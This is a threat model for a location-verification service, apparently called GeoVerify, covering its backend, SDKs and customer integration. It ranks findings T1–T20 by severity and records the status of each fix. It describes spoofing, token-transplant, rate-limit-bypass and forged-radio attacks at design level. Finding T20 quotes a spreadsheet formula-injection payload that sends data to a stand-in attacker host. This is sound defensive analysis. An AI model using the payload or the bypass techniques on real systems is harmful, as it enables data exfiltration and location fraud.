# Threat model

Scope: the protocol, the backend, both SDKs and the customer integration as they stood at
commit `e4fb5d2`. T1–T8 and part of T11 have since been fixed; each finding ends with its
status, and the table's last column summarises it. T17–T20 come from a security review of the
code added after that commit (device reputation, the learning dataset, the radio check) and are
fixed. File references in the findings describe
the code before the fixes. Findings marked **verified** were checked in the code (file references
below); the rest are design-level. Severities assume a customer using GeoVerify to gate
something worth money (payouts, check-ins, geo-restricted content, fraud decisions).

## 1. What we protect

| Asset | Why it matters |
|---|---|
| Integrity of the decision | The product: a `VERIFIED` that should not be is the main failure |
| Decision-token signing key | Whoever holds it can mint any decision for any tenant |
| Tenant secret keys (`sk_…`) | Read every verification record of a tenant |
| Availability of verification | Customers' users are blocked when it is down |
| Users' location data | Precise location in evidence, records, history and tokens |
| Play Integrity service account | Can decode tokens for the tenant's Google Cloud project |

## 2. Adversaries

| | Who | Capability |
|---|---|---|
| **A1** | Location spoofer on their own device | Full control of the device: root/jailbreak, hooks (Frida, LSPosed, tweaks), mock providers, emulators, modified app |
| **A2** | Scripted client | No app at all: extracts the public `pk_` key from the APK/IPA and talks HTTP directly |
| **A3** | Colluder / farm | A genuine device that *is* at the target location, used on behalf of others; device farms |
| **A4** | Network attacker | Public Wi-Fi, malicious proxy; no control of either endpoint |
| **A5** | Denial-of-service attacker | Many IPs, the public client key |
| **A6** | Insider / compromised infrastructure | Access to config, logs, key files, CI |

A1–A3 are the ones the product exists for. Everything the device sends is attacker data:
the only inputs the backend does not take from the client are **attestation verdicts**
(Apple / Google signatures), the **connection IP**, **server time**, and **history**.

## 3. Attack surface

| Entry point | Exposure | Auth | Attacker-controlled input |
|---|---|---|---|
| `POST /v1/challenges` | Internet | Public client key (effectively none) | `platform`, `app_id`, `install_id`, `verification_level`, `purpose` |
| `POST /v1/attestations/apple` | Internet | Public client key | `key_id`, `attestation_object` (CBOR + DER certificate parsing) |
| `POST /v1/verifications` | Internet | Public client key | The whole evidence document, the attestation envelope |
| `GET /v1/verifications/{id}` | Server-to-server | Secret key | Verification ID |
| `GET /v1/keys`, `/healthz`, `/metrics` (if enabled) | Internet | None | — |
| Outbound to Google `decodeIntegrityToken` | Backend → Google | Service account | Token contents (decoded by Google) |
| Config, signing key, service-account file | Backend host | File system | — (A6) |
| SDK inside the app process | User's device | — | Everything: OS APIs, storage, the SDK's own code and its result |
| Customer backend's token check | Customer infra | JWKS | The token the app forwards |
| Build and CI | GitHub, Gradle, npm | — | Actions, wrapper, dependencies (A6) |

## 4. Findings

Ranked by impact on decision integrity, then availability.

| ID | Severity | Finding | Status |
|---|---|---|---|
| T1 | **High** | `standard` accepts fabricated evidence with no attestation, and omitting attestation scores better than failing it | Fixed |
| T2 | **High** | The verification level is chosen by the client and is not in the decision token | Fixed |
| T3 | **High** | Decision tokens are not bound to the customer's user or session (token transplant, location relay) | Fixed (transplant); relay mitigated |
| T4 | **High** (availability) | One attacker can exhaust a tenant's shared challenge budget; per-IP limits are per IPv6 address | Fixed in the backend; edge limits are deployment work |
| T5 | Medium | History and impossible-travel are keyed on a client-generated install ID; an app-supplied `subject` let anyone who knew an account handle poison that account | Fixed when the customer registers the context with its `subject` |
| T6 | Medium | iOS: App Attest turns a jailbroken device into a signing oracle; no fraud-metric or farm detection | Mitigated (inherent residue) |
| T7 | Medium | Android: Play Integrity checks use the device tier only; farm and risky-app signals are ignored | Fixed (weights uncalibrated) |
| T8 | Medium | "Production" mode enforces only the signing key; unsafe dev settings are accepted | Fixed |
| T9 | Low | JWKS holds a single key, so the signing key cannot be rotated without breaking live tokens | Open |
| T10 | Low | `/metrics` is unauthenticated on the public listener when enabled | Refused in production by the preflight; separate listener open |
| T11 | Low | Resource limits: rate-limiter maps grow with distinct keys; no connection cap | Fixed |
| T12 | Low | Decision tokens carry precise location through the app and customer logs | Open |
| T13 | Low | CI and build supply chain not pinned | Open |
| T14 | Medium | The event store is a new long-lived dataset (pseudonymous keys, coarse location, 90 days) | Mitigated by design; access control is deployment work |
| T15 | Low | Outcome labels are customer-supplied: a tenant can mislabel its own verifications | Accepted while labels change no decision |
| T16 | Medium | The radio check (Wi-Fi/cell vs. GPS) rests on device-reported identifiers and third-party position data | Mitigated by design (score only); inherent residue on rooted devices |
| T17 | Medium (availability) | Verifications naming unknown or reused challenges were stored and logged to the dataset; nothing capped them | Fixed |
| T18 | Low | The DeviceCheck "bad device" bit is set on whatever device token the evidence carries, not necessarily the attesting device's | Mitigated (one flag per App Attest key); no full fix exists |
| T19 | Medium | Dropping or forging the App Attest receipt escaped the fraud risk metric | Fixed |
| T20 | Medium | Client-supplied strings reached the dataset CSV export unescaped (spreadsheet formula injection) | Fixed |

### T1. Attestation downgrade at `standard` (verified)

The `standard` policy has `attestation: 'preferred'` (`backend/src/risk/policy.ts:50`). A
missing attestation only matters when the policy says `required`
(`backend/src/risk/rules/attestation.ts:22`), and the Play Integrity device-tier rule
runs only when a token was sent (`attestation.ts:34`). So:

- **A2** with nothing but the public client key can POST a challenge, fabricate clean
  evidence (good accuracy, no mock flags, plausible motion, an IP near the claimed
  location), send `{"provider":"none","unavailable_reason":"unsupported"}`, and get
  `VERIFIED` with `assurance: unattested`. The live interop tests do exactly this and get
  `VERIFIED`.
- On Android, a device whose Play Integrity verdict is `none` or `basic` scores 50/35
  (`SUSPICIOUS`) if it sends the token, but nothing if it hooks the SDK to send `none`.
  **Failing attestation is penalised; not attesting is not.**
- `app_id` is unverified on this path, so the attacker can claim any registered app.

The only trace is `asr: unattested` in the token, and the docs do not tell customers to
check it.

*Fix:* at `standard`, cap an unattested result at `SUSPICIOUS` (or add a score that
crosses the threshold) unless the tenant explicitly opts in. Treat `none` from an install
that has attested before as a strong signal (attestation must be sticky per install or
key). In the SDK docs, require customers to check `asr` for anything valuable.

*Status: fixed.* Policy field `unattested` (`backend/src/risk/policy.ts`), default
`suspicious` at `standard`: rule `attestation.unattested` adds `suspiciousScore`, so an
unattested result is at best `SUSPICIOUS (ATTESTATION_UNAVAILABLE)`. Our own provider outage
(`decoder_unavailable`) does not count; an unknown App Attest key does. Rule
`attestation.downgrade` makes an install (App Attest key registered, or a valid attestation)
or account (`subject`) that attested in the last 90 days and stops attesting `SUSPICIOUS` at
best, even where unattested results are allowed. Tenants can opt out with
`unattested: "allow"` (`config/dev.json` does, for simulators); the production preflight
warns about it. The protocol and SDK docs tell customers to check `asr` and `lvl`.
Remaining: `app_id` is still unproven without attestation, which is now visible as
`asr: unattested` and capped.

### T2. Level is client-chosen and invisible in the token (verified)

`level = max(requested, tenant.minimumLevel)` (`backend/src/challenge/service.ts:57`), and
`requested` comes from the SDK configuration, which A1/A2 control. The token claims
(`backend/src/verification/service.ts:178`) carry no level. A customer that configured
its app for `high` cannot tell whether a token came from a `standard` verification; the
attacker requests `standard` and inherits T1.

*Fix:* add an `lvl` claim (and the field to the response and record). Customers should
check `lvl`, or set `minimumLevel` per tenant or per app on the backend so the client
cannot choose.

*Status: fixed.* The token has `lvl`, the response and record have `verification_level`, and
`apps[].minimumLevel` pins an app's level on the backend
(`max(requested, tenant minimum, app minimum)`).

### T3. No binding to the customer's user, session or action (verified)

The challenge request has no customer-supplied context, and the token's `sub`/`jti` are
the verification ID. A token proves that *some* install of the app passed *some*
verification. It does not prove that *this user* did it for *this action*:

- **Token transplant:** A3 at the location runs verifications and hands out the tokens
  (each valid for 10 minutes, unused `jti`); attackers submit them as their own.
- **Relay:** the attacker's account triggers a verification that a colluder's genuine
  device answers.

`jti` deduplication stops reuse, not first use by the wrong account.

*Fix:* let the customer backend start the verification. It calls a secret-key endpoint
(e.g. `POST /v1/verification-contexts`) or passes an opaque `context` (hash of user ID +
action + nonce) through the app into the challenge, and the token echoes it (`ctx`
claim). The customer accepts a token only if `ctx` matches the session it issued.
Physical relay by a colluder is still possible; per-account history (T5) and device
binding limit its scale.

*Status: fixed for token transplant.* The challenge takes optional `context` and `subject`
(1–128 URL-safe characters), which the token echoes as `ctx` and `subj` and the record
returns. Both SDKs expose them on `VerificationOptions` and validate them locally. A tenant
with `requireContext` gets `400 context_required` for a verification challenge without one
(the SDKs report `CONFIGURATION_INVALID`). The customer backend must still check `ctx` against
the session and mark it used; the protocol, SDK API and both READMEs say so. Relay by a
colluder at the location remains (see §6).

### T4. Tenant-wide lockout and IPv6 rate-limit bypass (verified)

Challenges are limited per IP (60/min) **and per tenant** (600/min, `backend/src/app.ts:62`,
`backend/config/dev.json`). The tenant bucket is keyed on the public client key, so ten IPs
at the per-IP limit drain it, and every genuine user of that tenant gets `429`. Per-IP keys
are full addresses (`backend/src/http/request.ts`, `clientIp`), so one IPv6 /64 gives an
attacker 2⁶⁴ fresh buckets.

*Fix:* key IPv6 limits on the /64 (or /56). Make the per-tenant limit a high safety valve
with alerting rather than a hard shared budget. Add per-install and per-app limits, and
put edge rate limiting or WAF in front. Consider requiring attestation for challenge
issuance on `high` tenants.

*Status: fixed in the backend.* Per-IP limits key IPv6 on the /64
(`backend/src/ratelimit/keys.ts`). The tenant-wide valve is off by default
(`challengesPerMinutePerClientKey: 0`); when set, tripping it logs
`tenant_challenge_valve_tripped` and counts in metrics. A per-install challenge limit
(default 10/min) stops one install hogging a shared IP's budget. Edge limiting stays
deployment work. Attestation before challenge issuance was not added: the attestation is
bound to the challenge, so it cannot precede it without a second round trip.

### T5. History keyed on a client-chosen install ID (verified)

History is per `tenant:platform:app:install` (`backend/src/verification/service.ts:130`),
and `install_id` is a UUID the client generates. A1/A2 rotate it on every request, so every
verification looks like a first install with no history, and `IMPOSSIBLE_TRAVEL` never
fires. Conversely, anyone who learns a victim's install ID can try to poison that
install's history, though `VERIFIED` is required to write history, and IDs are not
exposed outside the device and backend.

*Fix:* key history on something the attacker cannot mint freely: the App Attest key ID
(after registration) or the customer account (via T3's context). Rate-limit new install
IDs per IP or network.

*Status: fixed when the customer registers the context with its `subject`.* History and
attestation state are kept per install and per `subject` (tenant-wide,
`backend/src/history/subjects.ts`), so rotating the install ID no longer resets impossible travel
or the downgrade rule for that account.

The first version of this fix took `subject` from the app's challenge request and wrote account
state under it before the customer checked anything. The handle is stable and appears as `subj`
in every token the account's app receives, so anyone who learned it could verify far away under
it (the victim's next check then gets `IMPOSSIBLE_TRAVEL`) or mark the account as attested (the
victim's unattested checks then get `attestation.downgrade`). Now the customer backend registers
each one-time `context` with the account's `subject` through the secret-key
`POST /v1/verification-contexts` (docs/protocol.md §4.1). A challenge naming a registered context
takes the subject from the registration (`400 subject_mismatch` if the app names another), and
only such a bound subject reads or writes account state. A subject the app names on its own is
still echoed as `subj` but touches no account state. The first install to claim a context owns
it until it expires (10 minutes; SDK retries reuse it), so stealing a victim's binding needs that
victim's one-time context, not just their handle. On
iOS, an App Attest key is bound to one install, so a new install ID costs a new attested
key, which the registration limit and Apple's risk metric count (T6). Remaining: without a
`subject`, an attacker who does not attest can still rotate install IDs, though since T1
that caps them at `SUSPICIOUS`. Android has no per-device identity here (Play's device recall
is not used).

### T6. iOS: attestation ≠ device integrity (design)

App Attest proves a genuine app instance on genuine Apple hardware. It does not detect a
jailbroken OS. On a jailbroken iPhone, A1 can hook the genuine app to sign `request_hash`
over fabricated evidence: valid attestation, fake location. Jailbreak indicators are
client-side and hideable. A3 can register many keys (one per install ID) from a small
farm, and nothing counts them.

*Fix:* use App Attest **receipts** and Apple's fraud **risk metric** (receipt refresh)
to detect devices with abnormal key counts. Cap keys per device or IP over time. At
`high`, make jailbreak indicators reject rather than score.

*Status: mitigated.* The App Attest risk metric is scored (`attestation.risk_metric`, from
receipt refreshes; T19 closed a way around it). Key registrations are capped per IP or /64 per day
(`appAttestRegistrationsPerDayPerIp`, default 50; raise it behind carrier-grade NAT). Policy
`compromisedDeviceAction: "reject"` makes root, jailbreak and hooking indicators reject. It
is opt-in at both levels: AGENT.md §18 forbids treating jailbreak detection as absolute, and
at `high` those indicators already exceed `suspiciousScore`, so they never verify there.
Remaining: a well-hidden jailbreak with a genuine app can still sign fabricated evidence;
only device reputation and cross-request checks catch it. *Planned, not yet available:*
harder-to-hide jailbreak checks and an optional RASP adapter (docs/protocol.md §6.2,
"Stronger device-integrity protection"). They raise the cost but cannot close this gap,
because no hardware signal reports the iOS boot state to apps.

### T7. Android: verdict signals left unused (verified)

`evaluatePlayIntegrity` uses `requestDetails`, `appIntegrity` and the device tier only
(`backend/src/attestation/google/play-integrity.ts:51`). It ignores
`accountDetails.appLicensingVerdict`, `environmentDetails` (Play Protect, apps that can
capture the screen or control the device), and the device's recent-activity level, which
flags devices making unusually many integrity requests (farms). Rooted devices with
verdict-spoofing modules and leaked attestation keyboxes can report
`MEETS_DEVICE_INTEGRITY`. `high` accepts `device`, not only `strong`.

*Fix:* score `environmentDetails` and recent-activity levels. Allow `strong` as the
minimum for `high` tenants. Check licensing for paid apps.

*Status: fixed.* The verdict's recent device activity, Play Protect, app-access risk and
licensing fields are parsed (`playSignals`) and scored: `attestation.play_device_activity`
(LEVEL_4 30, LEVEL_3 15), `attestation.play_protect` (HIGH_RISK 25, MEDIUM_RISK 15),
`attestation.play_app_access` (`UNKNOWN_CONTROLLING` 20) and, with `requirePlayLicense`,
`attestation.play_licensing` (40). `minimumDeviceTier: "strong"` was already a per-tenant
override. Remaining: the weights are first guesses and none of this has met a real Google
verdict yet. *Planned, not yet available:* Android Key Attestation checked by the backend
(bootloader lock and verified-boot state from the device's secure hardware), which does not rely
on the Play verdict that hiding modules fake (docs/protocol.md §6.2, "Stronger device-integrity
protection"). Leaked attestation keyboxes remain a residue; the revocation list narrows it.

### T8. Production configuration is not enforced (verified)

With `NODE_ENV=production` the backend only refuses a missing `signingKeyPath`
(`backend/src/main.ts:15`). It still starts with:
- the App Attest `development` environment;
- an empty Android certificate-digest list (any signing certificate accepted:
  `play-integrity.ts:73`);
- the static IP table (no real anonymizer data, so the network rules are blind);
- `/metrics` on the public port;
- no TLS;
- in-memory stores. These are per process: run two instances and challenges, counters
  and history split. A naive shared-store replacement that isn't atomic (`GET` then
  `DEL`) reopens replay.

*Fix:* a production preflight that refuses each of these, and atomic consume and
counter-CAS requirements written into the store interfaces.

*Status: fixed.* With `NODE_ENV=production`, `backend/src/security/preflight.ts` refuses to
start on each item above except the stores, and warns about those, about missing IP
intelligence or attestation configuration, and about tenants that allow unattested results
or do not require a context. The store interfaces already state the atomicity requirement.

### T9. Single-key JWKS (verified)

`DecisionSigner.jwks()` returns only the current key (`backend/src/token/signer.ts:64`).
Rotating the key invalidates every unexpired token (TTL 10 min), and a compromised key
cannot be retired gracefully. *Fix:* sign with the current key and publish current +
previous (+ next).

### T10. `/metrics` unauthenticated (verified)

`backend/src/app.ts:54` serves metrics to anyone when `metricsEnabled` (true in
`dev.json`). They hold aggregate counts only (no identifiers), but they reveal traffic,
decision mix and rate-limit activity. *Fix:* a separate internal listener or auth.

### T11. Resource limits (verified)

Rate-limiter buckets live in maps swept every 30 s (`backend/src/ratelimit/token-bucket.ts`,
`main.ts:28`), so memory scales with the number of distinct keys seen in about a minute
(see T4 for IPv6). Header and request timeouts are set (`main.ts:26-27`), but there is no
`maxConnections`. *Fix:* cap the maps (LRU), set connection limits, rely on the edge for
volumetric attacks.

*Status: fixed.* Limiter maps keep at most 100 000 buckets, least recently used first out;
`server.maxConnections` (default 10 000) caps connections.

### T12. Location in the token (verified)

The token's `loc` claim carries the precise fix and passes through the app (logs,
analytics, crash reports) to the customer backend. *Fix:* let tenants choose coarse or no
location in the token (they can fetch it with the secret key), and document the token as
personal data.

### T13. Supply chain (verified)

GitHub Actions are pinned by tag (`@v4`), not by commit SHA. The Gradle wrapper has no
`distributionSha256Sum`. There is no wrapper validation or dependency scanning. The backend
has no runtime dependencies, which is a strength. *Fix:* pin SHAs, add the checksum and
`gradle/actions/wrapper-validation`, and add Dependabot.

### T14. The event store as a target (design)

Verification events are kept for 90 days by default for measuring and training models. They
hold no coordinates finer than ~11 km, no IP address, and no install ID, account handle,
context, evidence or token in clear, but they are pseudonymous personal data, and anyone
holding the pseudonym key can test a guessed install ID or account handle against the join
keys. *In place:* files are created `0600`; the pseudonym key is a separate secret
(`events.pseudonymKeyPath`); keys are tenant-scoped; retention deletes whole day files;
outcomes have no free-text field; a broken store never fails a verification. *Deployment:*
keep the key in the secret manager, restrict the directory or warehouse to the service and
the data team, encrypt it at rest, and state the retention in the customer agreement.

### T15. Label poisoning (design)

Outcomes come from the customer's backend and are taken as given: a tenant, or anyone holding
its secret key, can label fraud as legitimate or the reverse. Today labels only feed offline
evaluation and training for that tenant, so the harm is a misleading report. *Before* one
tenant's labels influence another tenant's decisions (pooled models or shared reputation):
weight each tenant's labels by how well they agree with the others and with hard evidence,
cap any one tenant's share, and prefer strong sources (`chargeback`, `manual_review`) over
weak ones (`user_report`).

### T16. Forged or replayed radio environment (design)

The Wi-Fi/cell check (docs/protocol.md §6.4) catches the common spoofers (mock location apps, a
hooked location API), which move the fix but not the radio. It does not stop:

- **Forged scans.** On a rooted or jailbroken device, hooking `WifiManager`, `TelephonyManager` or
  `NEHotspotNetwork` returns any list. BSSIDs near a target place are public in war-driving
  databases, so a capable attacker sends a consistent environment. The attestation's request hash
  covers the section, so this needs the device compromised, not just the client key (T1).
- **Replay.** Radio data carries no challenge-specific secret: a scan recorded at the target place
  can be replayed later from elsewhere. The challenge nonce prevents replaying a whole evidence
  document, not one section's content.
- **Relay.** A device or cheap access point at the target place rebroadcasting real BSSIDs
  (BSSIDs are not authenticated) passes, like a colluder there (T3).
- **Bad locator data.** A moved router or re-planned cell makes a genuine user look inconsistent;
  an attacker who can add records to a crowd-sourced database could do the same deliberately.
- **Third-party exposure.** With the Google locator, BSSIDs and cell identities leave the backend.

*In place:* the rule only adds risk (45 Wi-Fi-grade, 25 cell-grade) and never rejects alone;
both accuracy radii, a margin and the movement since the scan are given away; agreement never
lowers the score, so forging a consistent environment buys nothing beyond not triggering the
rule; missing radio data, unknown transmitters and locator outages skip the rule; matches that
disagree widen the static locator's estimate; nothing radio-specific is stored (docs/privacy.md).
*Not done:* a per-tenant radio map learned from attested, VERIFIED fixes would remove the Google
dependency and detect replayed scans that contradict recent ones; latency-based checks (round
trip to nearby infrastructure) do not depend on device-reported data at all.

### T17. Unbounded storage from requests with no valid challenge (verified)

A `POST /v1/verifications` naming a made-up `challenge_id` was hard-rejected, but each rejection
still signed a token, stored a verification record for 24 hours, appended a dataset event and
kept an index entry for the event retention (90 days). A challenge already used could also be
resubmitted with new bodies until it expired, each a new stored rejection. Only the public client
key was needed. Measured at the default per-IP limit, one IP added about 57 MB of heap a day and
about 1.9 GB of disk over the retention period, and junk rows flooded the learning dataset.

*Status: fixed.* Unknown, foreign and reused challenges still get a signed `REJECTED` answer
(`CHALLENGE_INVALID`, `REPLAY_DETECTED`), but no record (`GET /v1/verifications/{id}` answers 404)
and no dataset event; replays are counted in `geoverify_replays_total`. Everything still stored
needs a consumed challenge, which the challenge limits bound. The in-memory record store is capped
(200 000 records, oldest first). An unreadable event file no longer crashes startup.

### T18. Flagging someone else's device (verified)

With `deviceCheckFlag` on, a `REJECTED` decision with a valid App Attest assertion and a hard-fraud
rule sets a DeviceCheck bit on the device token carried in the evidence. Nothing ties that token to
the device whose key signed: Apple offers no link between DeviceCheck tokens and App Attest keys.
An attacker with the genuine app on their own iPhone and a victim's token for the same developer
team can submit simulated evidence carrying it, and the victim gets `DEVICE_REPUTATION_RISK` for
six months. Getting a victim's token is the hard part; Apple documents neither how tokens could be
obtained nor how long they stay valid.

*Status: mitigated.* Each App Attest key sets at most one flag, so each victim costs the attacker a
new key, which raises their own device's risk metric (T6) and counts against the registration
limit. The flag only adds risk (`SUSPICIOUS`), never rejects, and flagging is opt-in per app.
*Residual:* a determined attacker can still flag a few devices. Turn flagging off if that is
unacceptable for your users.

### T19. Escaping the App Attest risk metric (verified)

The receipt in an App Attest attestation is outside the nonce Apple signs, and registration stored
whatever arrived. With no receipt the key was never refreshed with Apple, so it never got a risk
metric. A forged receipt with a far-future "not before" time stopped refreshes silently, because
that time was read without verifying the receipt. A garbage receipt was rejected by Apple and
retried daily for ever. A device farm hooking the SDK or proxying the call used a key indefinitely
with no device-reputation score.

*Status: fixed.* Registration refuses an attestation without a receipt. The unverified not-before
time is capped at 24 hours. Apple's acceptance of the receipt (a new receipt or "not modified") is
recorded per key; a key with none 72 hours after registration gets
`attestation.risk_metric_unavailable` (score 30, `DEVICE_REPUTATION_RISK`), when the risk metric is
configured. Receipt chains now require CA certificates above an end-entity signer, so an ordinary
certificate under Apple Root CA - G3 cannot pose as the receipt signer's issuer. Client receipts are
still never trusted on their own: only Apple's answer is.

### T20. Formula injection in the dataset export (verified)

The device model, app version and SDK version come from client evidence with only a length check,
and were exported as CSV cells as they were. A cell such as `=HYPERLINK("https://evil/?"&A2,"x")`
runs when the data team opens the export in Excel, LibreOffice or Google Sheets, and can send other
rows (pseudonymous keys, coarse cells, fraud labels) to the attacker.

*Status: fixed.* String cells starting with `=`, `+`, `-`, `@`, tab or carriage return are prefixed
with `'` and quoted. Numbers are unchanged.

## 5. Customer-integration risks

The most likely real-world failures are in how customers use the result:

1. **Acting on the SDK's on-device result.** A1 hooks the SDK to return `Verified`. Only
   the signed token, checked server-side, counts.
2. **Weak token checks.** The signature must be verified with the algorithm pinned to
   `EdDSA`, along with `aud`, `exp`, single-use `jti`, `asr` (T1) and `lvl` (T2, once
   added). Refetch JWKS on an unknown `kid`.
3. **Not binding to the session** (T3) until context binding exists.
4. **Treating `SUSPICIOUS` as `VERIFIED`** or `UNABLE_TO_VERIFY` as fraud. Both are wrong
   by design.

A reference verifier (small libraries for Node, Go, Python, Java) would remove most of
these.

## 6. Accepted residual risks

These remain even after the fixes above and should be stated to customers:

- **Hardware GNSS spoofing** (SDR transmitters) looks like genuine GPS to the phone and
  the OS.
- **A compromised device running the genuine app** can attach genuine attestation to
  fabricated coordinates. Attestation proves the app, not the location.
- **A colluder physically at the location** can verify on someone's behalf (T3 narrows,
  not closes, this).
- **Residential proxies** near the claimed location defeat IP/GPS correlation.
- **A forged or relayed radio environment** defeats the Wi-Fi/cell check on a compromised device
  or with hardware at the target place (T16).
- **The rules and weights are documented**, and evidence is client-supplied, so a capable
  attacker sends evidence that triggers nothing. Only server-side signals (attestation,
  IP, history, time) are hard to fake.
- **Client-side detection** (root, jailbreak, hooks, emulator) is always bypassable; it
  raises the cost for unsophisticated attackers only.

## 7. What is already solid

- Single-use challenges, consumed atomically; identical retries are idempotent, anything
  else is `REPLAY_DETECTED`.
- `request_hash` binds the challenge, nonce and the exact evidence bytes; registration and
  verification challenges cannot be swapped (purpose checks).
- App Attest: certificate chain to Apple's root with validity dates, nonce extension, key
  ID, rpId, environment, a strictly increasing counter with compare-and-set, and keys bound
  to tenant, app and install.
- Play Integrity: request hash, package, token age and app recognition are hard checks.
- Ed25519 tokens with the algorithm pinned in our verifier; tenant isolation on record
  lookup; secret keys stored as SHA-256 and compared in constant time.
- `X-Forwarded-For` is honoured only from configured proxies; 64 KiB body cap; header and
  request timeouts.
- Logs carry no location or IP. History is rounded (~110 m), short-lived and written only
  for `VERIFIED`.
- The SDKs refuse `sk_` keys and non-loopback HTTP, store the install ID out of backups,
  and keep App Attest key IDs `ThisDeviceOnly`.

## 8. Suggested order

Done: T1–T8 and T11. Next:

1. **T9**: multi-key JWKS, before any production deployment.
2. Real-device testing of the T6/T7 signals and calibration of their weights.
3. **T10, T12, T13**, plus a reference token verifier for customers (checks `aud`, `exp`,
   `jti`, `lvl`, `asr`, `ctx`, `subj`).
